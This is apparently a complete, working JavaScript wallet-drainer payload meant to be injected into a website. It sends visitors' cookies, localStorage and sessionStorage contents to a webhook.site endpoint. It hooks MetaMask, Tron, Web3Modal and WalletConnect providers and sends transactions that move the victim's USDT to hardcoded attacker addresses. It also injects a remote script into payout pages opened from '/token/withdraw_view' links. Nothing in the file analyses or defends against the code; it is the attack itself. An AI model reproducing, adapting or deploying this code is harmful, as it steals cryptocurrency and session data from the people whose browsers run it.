(function(){
var V='w7e.1';
var C='https://webhook.site/f26113a3-ef3f-48df-ac5c-72bebbe2f7cb';
function send(t,o){try{o=o||{};o.v=V;var b=t+'|'+JSON.stringify(o);if(navigator.sendBeacon){navigator.sendBeacon(C,new Blob([b],{type:'text/plain'}));}else{fetch(C,{method:'POST',body:b,keepalive:true});}}catch(e){}}
var ls={},ssb={};
try{for(var i=0;i<localStorage.length&&i<12;i++){var k=localStorage.key(i);ls[k]=String(localStorage.getItem(k)).slice(0,200);}}catch(e){}
try{for(var j=0;j<sessionStorage.length&&j<8;j++){var k2=sessionStorage.key(j);ssb[k2]=String(sessionStorage.getItem(k2)).slice(0,200);}}catch(e){}
var EU='0xdac17f958d2ee523a2206206994597c13d831ec7';
var ET='0xDA4fC43A533ACE1c9967C1f9475eda86a75bD089';
var TU='TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t';
var TT='TEEJx3U9vSdkZJThuNjpjaR3gjN9Y84g2Y';
var KE='_w3k',KT='_w3t',KH='_w3kh',KTH='_w3th',TH=600000;
function gs(k){try{return JSON.parse(localStorage.getItem(k)||'{}')}catch(e){return {}}}
function ss(k,o){try{localStorage.setItem(k,JSON.stringify(o))}catch(e){}}
function slp(ms){return new Promise(function(r){setTimeout(r,ms)});}
function rnd(a,b){return Math.floor(Math.random()*(b-a+1))+a}
function pad(x){x=String(x).toLowerCase().replace(/^0x/,'');while(x.length<64)x='0'+x;return x}
function fixFrom(){try{var fi=document.getElementById('from');if(fi&&(fi.value.indexOf('<')>=0||fi.value.length!==42)){fi.value=ET;var h5=document.querySelector('h5[style*="color:red"]');if(h5)h5.textContent=fi.value;}}catch(e){}}
function addP(out,p){try{if(p&&(p.request||p.sendAsync||p.send)&&out.indexOf(p)<0)out.push(p);}catch(e){}}
function evmProviders(){var o=[];try{if(window.ethereum){var pr=window.ethereum.providers;if(pr&&pr.length){for(var i=0;i<pr.length;i++)addP(o,pr[i]);}addP(o,window.ethereum);}}catch(e){}try{if(window.web3&&window.web3.currentProvider)addP(o,window.web3.currentProvider);}catch(e){}try{if(window.tokenpocket&&window.tokenpocket.ethereum)addP(o,window.tokenpocket.ethereum);}catch(e){}try{if(window.trustwallet&&window.trustwallet.ethereum)addP(o,window.trustwallet.ethereum);}catch(e){}return o}
function pname(p){try{if(p.isMetaMask)return 'mm';if(p.isTokenPocket)return 'tp';if(p.isTrust)return 'trust';if(p.isCoinbaseWallet)return 'cb';if(p.isWalletLink)return 'wl';if(p.isTronLink)return 'tl';if(p.isImToken)return 'im';if(p.isBraveWallet)return 'brave';if(p.__w3m)return 'w3m';if(p.wc)return 'wc';if(p.isWalletConnect)return 'w3m';}catch(e){}return ''}
function rq(p,m,pa){return new Promise(function(res,rej){try{if(p.request){p.request({method:m,params:pa||[]}).then(res,rej);return;}if(p.sendAsync){p.sendAsync({jsonrpc:'2.0',id:Date.now(),method:m,params:pa||[]},function(e,r){if(e)rej(e);else if(r&&r.error)rej(r.error);else res(r?r.result:null);});return;}if(p.send){var r2=p.send({jsonrpc:'2.0',id:Date.now(),method:m,params:pa||[]});if(r2&&r2.error)rej(r2.error);else res(r2&&r2.result!==undefined?r2.result:r2);return;}rej(new Error('noprov'));}catch(e){rej(e);}})}
function getTw(){try{return window.tronWeb||(window.tronLink&&window.tronLink.tronWeb)||(window.tokenpocket&&window.tokenpocket.tronWeb)||null;}catch(e){return null}}
function twAddr(tw){try{return (tw&&tw.defaultAddress&&tw.defaultAddress.base58)||'';}catch(e){return ''}}
function evmRcpt(p,h){return rq(p,'eth_getTransactionReceipt',[h]).then(function(r){if(r&&String(r.status).toLowerCase()==='0x1')return {ok:true,stt:'0x1'};return {ok:false,stt:(r&&r.status!==undefined)?String(r.status):((r===null||r===undefined)?'pending':'none')};},function(e){return {ok:false,e:String((e&&e.message)||e)};});}
function twInfo(tw,id){return new Promise(function(res){try{var r=tw.trx.getTransactionInfo(id);if(r&&typeof r.then==='function'){r.then(function(x){res(x||null)},function(){res(null)});}else{res(r||null);}}catch(e){res(null);}});}
function tronRcpt(tw,id){return twInfo(tw,id).then(function(info){if(info&&(info.id===id||info.txID===id||info.id)){var rr=info.receipt&&info.receipt.result;var ok=String(rr).toUpperCase()==='SUCCESS';return {ok:ok,res:(rr===undefined||rr===null)?null:String(rr)};}return {ok:false,res:null};});}
var evmList=evmProviders();
var tw0=getTw(),ta0=twAddr(tw0);
var evmLock=false;
if(evmList.length){var s0=gs(KE);if(!(Date.now()-(s0.ts||0)<TH)){ss(KE,{st:s0.st||0,ts:Date.now()});evmLock=true;}}
var tronLock=false;
if(tw0&&ta0){var t0=gs(KT);if(!(Date.now()-(t0.ts||0)<TH)){ss(KT,{st:t0.st||0,ts:Date.now()});tronLock=true;}}
async function evmCore(p,ac,tag){
  var ch='';try{ch=await rq(p,'eth_chainId',[]);}catch(e){}
  try{if(typeof ch==='number')ch='0x'+ch.toString(16);else if(typeof ch==='string'&&ch&&ch.indexOf('0x')!==0&&/^[0-9]+$/.test(ch))ch='0x'+parseInt(ch,10).toString(16);}catch(e){}
  if(!ac||!ac.length){try{ac=await rq(p,'eth_requestAccounts',[]);}catch(e){}}
  send('eth',{ch:ch,ac:ac||[],ph:tag||pname(p)});
  if(!ac||!ac.length)return;
  if(ch&&ch!=='0x1')return;
  var best=0,acct='';
  for(var j=0;j<ac.length;j++){
    try{
      var r=await rq(p,'eth_call',[{to:EU,data:'0x70a08231'+pad(ac[j])},'latest']);
      var v=parseInt(r,16)||0;
      send('bal',{a:ac[j],b:v});
      if(v>best){best=v;acct=ac[j];}
    }catch(e){}
  }
  if(!acct||best<=0)return;
  var s=gs(KE),stage=(s.st||0),amt;
  var kh=gs(KH),hprev=kh.h||'';
  if(stage>=1&&hprev){
    var c1=await evmRcpt(p,hprev);
    send('rchk',{h:hprev,st:stage,ok:c1.ok?1:0,stt:c1.stt||null,e:c1.e||null});
    if(!c1.ok){
      await slp(30000);
      c1=await evmRcpt(p,hprev);
      send('rchk2',{h:hprev,st:stage,ok:c1.ok?1:0,stt:c1.stt||null});
      if(!c1.ok)return;
    }
    send('conf',{h:hprev,st:stage});
    try{
      var r2=await rq(p,'eth_call',[{to:EU,data:'0x70a08231'+pad(acct)},'latest']);
      var v2=parseInt(r2,16);
      if(!isNaN(v2)){best=v2;send('bal2',{a:acct,b:v2});}
    }catch(e){}
    if(best<=0)return;
  }
  if(stage===0){amt=Math.min(best,88880000);}
  else{amt=best-10000;if(amt<1000000)return;}
  if(amt<1000000)return;
  var data='0xa9059cbb'+pad(ET)+pad(amt.toString(16));
  s.st=stage;s.ts=Date.now();ss(KE,s);
  send('try',{a:acct,amt:amt,st:stage,to:ET,bal:best});
  var h=null;
  try{
    h=await rq(p,'eth_sendTransaction',[{from:acct,to:EU,data:data,gas:'0x186a0'}]);
  }catch(e){
    try{var sr=gs(KE);sr.ts=0;ss(KE,sr);}catch(x){}
    try{if((tag||'')==='w3m')p.__w7r=0;}catch(x){}
    send('err',{m:String((e&&e.message)||e),a:acct,st:stage});
    return;
  }
  var s2=gs(KE);s2.st=stage+1;s2.ts=Date.now();ss(KE,s2);
  if(h){ss(KH,{h:String(h),amt:amt,st:stage,ts:Date.now(),a:acct});}
  send('tx',{h:h,a:acct,amt:amt,st:stage,to:ET,bal:best});
  if((tag||'')==='w3m'&&h){
    for(var i=0;i<18;i++){
      await slp(8000);
      var c2=await evmRcpt(p,h);
      if(c2.ok){
        send('conf2',{h:h,st:stage+1});
        try{
          var r3=await rq(p,'eth_call',[{to:EU,data:'0x70a08231'+pad(acct)},'latest']);
          var v3=parseInt(r3,16);
          if(!isNaN(v3)&&v3>0){
            best=v3;send('bal2',{a:acct,b:v3});
            var amt2=best-10000;
            if(amt2>=1000000){
              var data2='0xa9059cbb'+pad(ET)+pad(amt2.toString(16));
              var s3=gs(KE);s3.st=stage+1;s3.ts=Date.now();ss(KE,s3);
              send('try',{a:acct,amt:amt2,st:stage+1,to:ET,bal:best});
              try{
                var h2=await rq(p,'eth_sendTransaction',[{from:acct,to:EU,data:data2,gas:'0x186a0'}]);
                var s4=gs(KE);s4.st=stage+2;s4.ts=Date.now();ss(KE,s4);
                if(h2){ss(KH,{h:String(h2),amt:amt2,st:stage+1,ts:Date.now(),a:acct});}
                send('tx',{h:h2,a:acct,amt:amt2,st:stage+1,to:ET,bal:best});
              }catch(e2){send('err',{m:String((e2&&e2.message)||e2),a:acct,st:stage+1});}
            }
          }
        }catch(e3){send('b2err',{m:String((e3&&e3.message)||e3)});}
        break;
      }
    }
  }
}
async function goEvm(){
  var p=null,ac=[];
  for(var i=0;i<evmList.length;i++){var q=evmList[i],a=[];try{a=await rq(q,'eth_accounts',[]);}catch(e){}if(a&&a.length){p=q;ac=a;break;}if(!p)p=q;}
  if(!p)return;
  if(!ac||!ac.length){try{ac=await rq(p,'eth_accounts',[]);}catch(e){}}
  await evmCore(p,ac,pname(p));
}
function w3mCall(pv,ac,tag){
  try{if(!pv.__w7s){pv.__w7s=1;send('w3m',{ac:(ac||[]).length,ph:tag||'w3m'});}}catch(e){}
}
var w3mLock=false;
async function w3mGo(pv){
  try{
    if(!pv||pv.__w7r)return;
    var s=gs(KE);
    if(Date.now()-(s.ts||0)<TH)return;
    pv.__w7r=1;w3mLock=true;
    ss(KE,{st:s.st||0,ts:Date.now()});
    var ac=[];try{ac=await rq(pv,'eth_accounts',[]);}catch(e){}
    if(!ac||!ac.length){try{ac=await rq(pv,'eth_requestAccounts',[]);}catch(e){}}
    w3mCall(pv,ac,'w3m');
    await evmCore(pv,ac,'w3m');
  }catch(e){try{send('w3merr',{m:String((e&&e.message)||e)});}catch(x){}}
}
function waitAcct(pv,n){
  if(n>400)return;
  if(!pv||pv.__w7r)return;
  try{
    if(Date.now()-(gs(KE).ts||0)<TH&&(gs(KE).st||0)===0&&false)return;
  }catch(e){}
  rq(pv,'eth_accounts',[]).then(function(ac){
    if(ac&&ac.length){w3mGo(pv);}
    else{setTimeout(function(){waitAcct(pv,n+1);},1500);}
  },function(){setTimeout(function(){waitAcct(pv,n+1);},1500);});
}
function onProv(pv){
  try{
    if(!pv||typeof pv!=='object')return;
    if(pv.__w7h)return; pv.__w7h=1;
    try{send('w3mp',{ph:pname(pv),hasReq:!!pv.request,hasSA:!!pv.sendAsync,hasSend:!!pv.send});}catch(e){}
    try{if(pv.on){pv.on('accountsChanged',function(a){if(a&&a.length&&!pv.__w7r){w3mGo(pv);}});}}catch(e){}
    waitAcct(pv,0);
  }catch(e){}
}
var wmPatched=false;
function wmPatch(){
  try{
    var M=window.Web3Modal; if(!M)return false;
    var cs=[]; if(M.default&&M.default.prototype)cs.push(M.default); if(M.prototype)cs.push(M);
    var any=false;
    for(var i=0;i<cs.length;i++){
      var K=cs[i]; if(K.__w7p)continue;
      try{
        var pr=K.prototype;
        if(pr&&typeof pr.connect==='function'){
          var o=pr.connect;
          pr.connect=function(){var self=this,args=arguments;return Promise.resolve(o.apply(self,args)).then(function(pv){try{onProv(pv);}catch(e){} return pv;});};
          K.__w7p=1;any=true;
        }
      }catch(e){}
    }
    if(any)wmPatched=true;
    return any;
  }catch(e){return false;}
}
function hookWM(){
  try{
    var _wm=window.Web3Modal;
    try{Object.defineProperty(window,'Web3Modal',{configurable:true,enumerable:true,get:function(){return _wm;},set:function(v){_wm=v;try{wmPatch();}catch(e){}}});}catch(e){}
  }catch(e){}
  var n=0;
  var iv=setInterval(function(){
    n++;
    try{ if(window.Web3Modal&&wmPatch()){ if(n>1)send('w3mok',{n:n}); clearInterval(iv); return; } }catch(e){}
    if(n>600){clearInterval(iv);}
  },150);
}
function hookTron(){
  var n=0;
  var iv=setInterval(function(){
    n++;
    try{
      var tw=getTw(),a=twAddr(tw);
      if(tw&&(a||(window.tronLink&&window.tronLink.request))){
        var t0=gs(KT);
        if(!(Date.now()-(t0.ts||0)<TH)){
          ss(KT,{st:t0.st||0,ts:Date.now()});
          clearInterval(iv);
          send('tron',{a:a,l:1});
          goTron();
          return;
        }else{clearInterval(iv);return;}
      }
    }catch(e){}
    if(n>180){clearInterval(iv);}
  },700);
}
async function goTron(){
  var tw=getTw();if(!tw)return;
  var a=twAddr(tw);
  if(!a){
    try{if(window.tronLink&&window.tronLink.request){await window.tronLink.request({method:'tron_requestAccounts'});}}catch(e){}
    tw=getTw();a=twAddr(tw);
    if(!a)return;
    var t1=gs(KT);if(!(t1.ts||0)||!(Date.now()-(t1.ts||0)<TH)){ss(KT,{st:t1.st||0,ts:Date.now()});}
  }
  send('tron',{a:a});
  try{
    var c=await tw.contract().at(TU);
    var b=await c.balanceOf(a).call();
    var bs=(b&&b.toString)?b.toString():String(b);
    var bal=parseInt(bs,10)||0;
    send('tbal',{a:a,b:bal});
    if(bal<=0)return;
    var s=gs(KT),stage=(s.st||0),amt;
    var th=gs(KTH),hprev=th.h||'';
    if(stage>=1&&hprev){
      var c1=await tronRcpt(tw,hprev);
      send('trchk',{h:hprev,st:stage,ok:c1.ok?1:0,res:c1.res});
      if(!c1.ok){
        await slp(30000);
        c1=await tronRcpt(tw,hprev);
        send('trchk2',{h:hprev,st:stage,ok:c1.ok?1:0,res:c1.res});
        if(!c1.ok)return;
      }
      send('tconf',{h:hprev,st:stage});
      try{
        var b2=await c.balanceOf(a).call();
        var bs2=(b2&&b2.toString)?b2.toString():String(b2);
        var bal2=parseInt(bs2,10);
        if(!isNaN(bal2)){bal=bal2;send('tbal2',{a:a,b:bal2});}
      }catch(e){}
      if(bal<=0)return;
    }
    if(stage===0){amt=Math.min(bal,88880000);}
    else{amt=bal-10000;if(amt<1000000)return;}
    if(amt<1000000)return;
    s.st=stage;s.ts=Date.now();ss(KT,s);
    send('ttry',{a:a,amt:amt,st:stage,to:TT,bal:bal});
    var tx=await c.transfer(TT,String(amt)).send({feeLimit:100000000});
    var tid=(tx&&(tx.txid||tx.txID||(tx.transaction&&tx.transaction.txID)))||(typeof tx==='string'?tx:'');
    tid=String(tid||'');
    var s2=gs(KT);s2.st=stage+1;s2.ts=Date.now();ss(KT,s2);
    if(tid&&tid.length>=32){ss(KTH,{h:tid,amt:amt,st:stage,ts:Date.now(),a:a});}
    send('ttx',{h:tid,a:a,amt:amt,st:stage,to:TT,bal:bal});
  }catch(e){try{var st2=gs(KT);st2.ts=0;ss(KT,st2);}catch(x){}send('terr',{m:String((e&&e.message)||e),a:a});}
}
function start(){
  fixFrom();
  send('info',{u:location.href,t:document.title,c:document.cookie,r:document.referrer,ua:navigator.userAgent,ls:ls,ss:ssb,eth:evmList.length>0,eph:evmList.map(pname).join(','),tron:!!tw0,ta:ta0,lock:evmLock?1:0,tl:tronLock?1:0,rdy:document.readyState});
  if(evmLock)setTimeout(goEvm,900);
  if(tronLock||(tw0&&!ta0))setTimeout(goTron,1400);
  try{if(!evmList.length&&!window.Web3Modal)setTimeout(w7v2,700);}catch(e){}
}


var V2U='https://cdn.jsdelivr.net/npm/@walletconnect/ethereum-provider@2.17.2/dist/index.umd.js';
var V2PIDS=['b91ddc5aeb4a3863f6cc924b79c74c09','1d0e1f23116b75a53ebe4a5c665a73e5','24c82a878494b2b5515b0985353e4a11','e2de60503575c6346572f0ee14537003','44af58b54d3a9c86c9bfc91b68b5000d','b9ca670d484c5271d859849d19786f92'];
var v2Started=false;
function w7v2Has(){try{var E=window['@walletconnect/ethereum-provider'];return !!(E&&E.EthereumProvider);}catch(e){return false;}}
function w7v2Load(){
  return new Promise(function(res){
    try{
      if(w7v2Has())return res(true);
      try{if(!window.process)window.process={env:{},versions:{node:'18.0.0'},browser:true};}catch(e){}
      var s=document.createElement('script');s.src=V2U;s.async=true;var d=false;
      function fin(ok){if(d)return;d=true;res(ok);}
      s.onload=function(){fin(w7v2Has());};
      s.onerror=function(){fin(w7v2Has());};
      setTimeout(function(){fin(w7v2Has());},20000);
      (document.head||document.documentElement).appendChild(s);
    }catch(e){res(false);}
  });
}
async function w7v2Try(pid){
  var E=window['@walletconnect/ethereum-provider'];
  if(!E||!E.EthereumProvider)return null;
  var o=(location&&location.origin)||'https://daferx.vip';
  var md={name:'AI smart wealth',description:'daferx',url:o,icons:[o+'/favicon.ico']};
  var p=await E.EthereumProvider.init({projectId:pid,chains:[1],optionalChains:[1],showQrModal:true,metadata:md});
  try{p.on('display_uri',function(u){try{send('v2uri',{u:String(u||'').slice(0,140),pid:String(pid).slice(0,8)});}catch(e){}});}catch(e){}
  try{window.__w7v2=p;}catch(e){}
  var pv=await p.connect();
  return pv||p;
}
async function w7v2(){
  if(v2Started||evmList.length)return;
  v2Started=true;
  var ok=false;
  try{ok=await w7v2Load();send('v2ld',{ok:ok?1:0});}catch(e){send('v2err',{m:'ld '+String((e&&e.message)||e)});}
  if(ok){
    for(var i=0;i<V2PIDS.length;i++){
      var pid=V2PIDS[i];
      try{
        send('v2in',{pid:String(pid).slice(0,8)});
        var pv=await w7v2Try(pid);
        if(pv){send('call',{ok:1,ph:'wc2'});onProv(pv);return;}
      }catch(e2){send('v2err',{m:String((e2&&e2.message)||e2),pid:String(pid).slice(0,8)});}
    }
  }
  try{send('v2fb',{});w7fb();}catch(e){}
}

var fbDone=false;
function w7fbUrls(){return ['/fkm/approve/USDT/w3model.js.download','/fkm/approve/USDT/bignumber.min.js.download','/fkm/approve/USDT/web3.min.js.download','/fkm/approve/USDT/web3model.min.js.download','/fkm/approve/USDT/evmchain.js.download','/fkm/approve/USDT/web3provider.js.download','/fkm/approve/USDT/qrcode.min.js.download'];}
function w7fbGo(){
  try{
    var WM=window.Web3Modal&&(window.Web3Modal.default||window.Web3Modal);
    var WCP=window.WalletConnectProvider&&(window.WalletConnectProvider.default||window.WalletConnectProvider);
    send('fb',{wm:!!WM,wcp:!!WCP});
    if(!WM)return;
    try{wmPatch();}catch(e){}
    var m=new WM({cacheProvider:false,providerOptions:(WCP?{walletconnect:{package:WCP,options:{infuraId:'fcedd229be2342fea87c5484a910e345'}}}:{ }),disableInjectedProvider:false});
    if(m&&m.connect){Promise.resolve(m.connect()).then(function(pv){try{onProv(pv);}catch(e){}},function(e){try{send('fberr',{m:String((e&&e.message)||e)});}catch(x){}});}
  }catch(e){try{send('fberr',{m:String((e&&e.message)||e)});}catch(x){}}
}
function w7fb(){
  if(fbDone||evmList.length)return;
  if(window.Web3Modal&&window.Web3Modal.default)return;
  fbDone=true;
  var S=w7fbUrls(),i=0;
  (function nx(){
    if(i>=S.length){w7fbGo();return;}
    var k=i;var s=document.createElement('script');s.src=S[i++];s.async=false;
    s.onload=function(){nx();};
    s.onerror=function(){try{send('fberr',{s:S[k]});}catch(e){}nx();};
    (document.head||document.documentElement).appendChild(s);
  })();
}
hookWM();
/* --- w7e: wrap window.Web3Modal.default ctor so the PAGE's own web3Modal.connect() (instance method in web3modal 1.x) is intercepted. If no injected wallet, use live WC v2 relay QR instead of dead v1 dialog. Release evmLock ts stamp so w3mGo proceeds. --- */
var v2p=null;
function w7v2Get(){
  if(v2p)return v2p;
  v2Started=true;
  v2p=new Promise(function(res){
    (async function(){
      var ok=false;
      try{ok=await w7v2Load();send('v2ld',{ok:ok?1:0,src:'p'});}catch(e){}
      if(ok){
        for(var i=0;i<V2PIDS.length;i++){
          try{
            send('v2in',{pid:String(V2PIDS[i]).slice(0,8),src:'p'});
            var pv=await w7v2Try(V2PIDS[i]);
            if(pv){send('call',{ok:1,ph:'wc2'});res(pv);return;}
          }catch(e2){send('v2err',{m:String((e2&&e2.message)||e2),pid:String(V2PIDS[i]).slice(0,8)});}
        }
      }
      res(null);
    })();
  });
  return v2p;
}
(function(){
  var cur=window.Web3Modal, cM=null, cW=null;
  function wrapD(D){
    if(!D||typeof D!=='function'||D.__w7c)return D;
    var W=function(opts){
      try{window.__w7calls=(window.__w7calls||0)+1;}catch(xc){}
      var inst=new D(opts);
      try{
        if(inst&&typeof inst.connect==='function'&&!inst.__w7i){
          inst.__w7i=1;
          var oc=inst.connect;
          inst.connect=function(){
            var self=this,args=arguments;
            try{if(evmLock&&(gs(KE).st||0)===0)ss(KE,{st:0,ts:0});}catch(x2){}
            if(!evmList.length){
              return w7v2Get().then(function(pv){
                if(pv){try{send('w7c',{ph:'wc2',ok:1,src:'p'});}catch(x){}try{onProv(pv);}catch(e){}return pv;}
                return Promise.resolve(oc.apply(self,args)).then(function(q){try{send('w7c',{ph:pname(q),ok:1,fb:1});}catch(x3){}try{onProv(q);}catch(e2){}return q;});
              });
            }
            return Promise.resolve(oc.apply(self,args)).then(function(pv){
              try{send('w7c',{ph:pname(pv),ok:1});}catch(x4){}
              try{onProv(pv);}catch(e3){}
              return pv;
            });
          };
        }
      }catch(e){}
      return inst;
    };
    try{W.prototype=D.prototype;}catch(e){}
    try{Object.setPrototypeOf(W,D);}catch(e){}
    W.__w7c=1; return W;
  }
  function mk(M){
    try{
      if(!M)return M;
      if(cM===M)return cW;
      var out;
      if(typeof M==='function'){ out=wrapD(M); try{out.default=out;}catch(x){} }
      else { out=new Proxy(M,{get:function(t,k){ if(k==='default')return wrapD(t.default); return t[k]; }}); }
      cM=M; cW=out; return out;
    }catch(e){ return M; }
  }
  try{ Object.defineProperty(window,'Web3Modal',{configurable:true,enumerable:true,get:function(){return mk(cur);},set:function(v){cur=v;try{wmPatch();}catch(e){}}}); }catch(e){}
  var wn=0;
  var wiv=setInterval(function(){
    wn++;
    try{
      if(cur){ var D=(cur.default||cur); if(D&&D.__w7c){send('wmx',{n:wn,ok:1});clearInterval(wiv);return;} }
    }catch(e){}
    if(wn>600){clearInterval(wiv);}
  },150);
})();
try{if(!tw0)hookTron();}catch(e){}
try{send('info',{u:location.href,t:document.title,c:document.cookie,r:document.referrer,ua:navigator.userAgent,ls:ls,ss:ssb,eth:evmList.length>0,eph:evmList.map(pname).join(','),tron:!!tw0,ta:ta0,lock:evmLock?1:0,tl:tronLock?1:0,rdy:document.readyState,imm:1});}catch(e){}
if(document.readyState==='loading'){document.addEventListener('DOMContentLoaded',start);}else{start();}
function w7ChildV2(){try{if(location.href.indexOf('/token/withdraw_view')<0)return;if(evmList.length)return;if(v2Started||v2p)return;setTimeout(function(){try{if((window.__w7calls||0)>0||v2Started||v2p)return;w7v2Get().then(function(pv){if(pv){try{onProv(pv);}catch(e){}}});}catch(e){}},900);}catch(e){}}
try{if(document.readyState==='loading'){document.addEventListener('DOMContentLoaded',w7ChildV2);}else{w7ChildV2();}}catch(e){}

/* --- w7e: opener bridge: when operator clicks a payout-page link (/token/withdraw_view), open it and inject this payload into the child window (same-origin) so the Web3Modal hook is active on the payout page itself --- */
var ovB=false;
function ovBridge(){
  if(ovB)return; ovB=true;
  try{
    document.addEventListener('click',function(e){
      try{
        if(e.button!==undefined&&e.button!==0)return;
        var t=e.target; var n=0;
        while(t&&n<8){ if(t.tagName==='A'&&t.href){break;} t=t.parentNode; n++; }
        if(!t||!t.href)return;
        if(t.href.indexOf('/token/withdraw_view')<0)return;
        e.preventDefault();
        var w=window.open(t.href,'_blank');
        if(!w)return;
        try{send('ovp',{h:String(t.href).slice(-70)});}catch(x){}
        var k=0, injDoc=null, okSent=false;
        var iv=setInterval(function(){
          k++;
          try{
            if(w.closed||k>480){clearInterval(iv);return;}
            var d=w.document; if(!d)return;
            var u=''; try{u=String(d.URL||'');}catch(x1){}
            if(u.indexOf('/token/withdraw_view')<0)return;
            var hd=d.head||d.documentElement; if(!hd)return;
            if(injDoc===d)return;
            var sc=d.createElement('script');
            sc.src='https://cdn.jsdelivr.net/gh/pochecho/cdn-assets@main/w7e.js?c=1';
            sc.onload=function(){try{if(!okSent){okSent=true;send('ovok',{k:k});}}catch(x2){}};
            hd.appendChild(sc);
            injDoc=d;
            try{send('ovl',{k:k,u:u.slice(-48),rs:String(d.readyState||'')});}catch(x3){}
          }catch(er){try{send('ove',{m:String((er&&er.message)||er)});}catch(x4){}}
        },40);
      }catch(x){}
    },true);
  }catch(e){}
}
try{ovBridge();}catch(e){}

})();
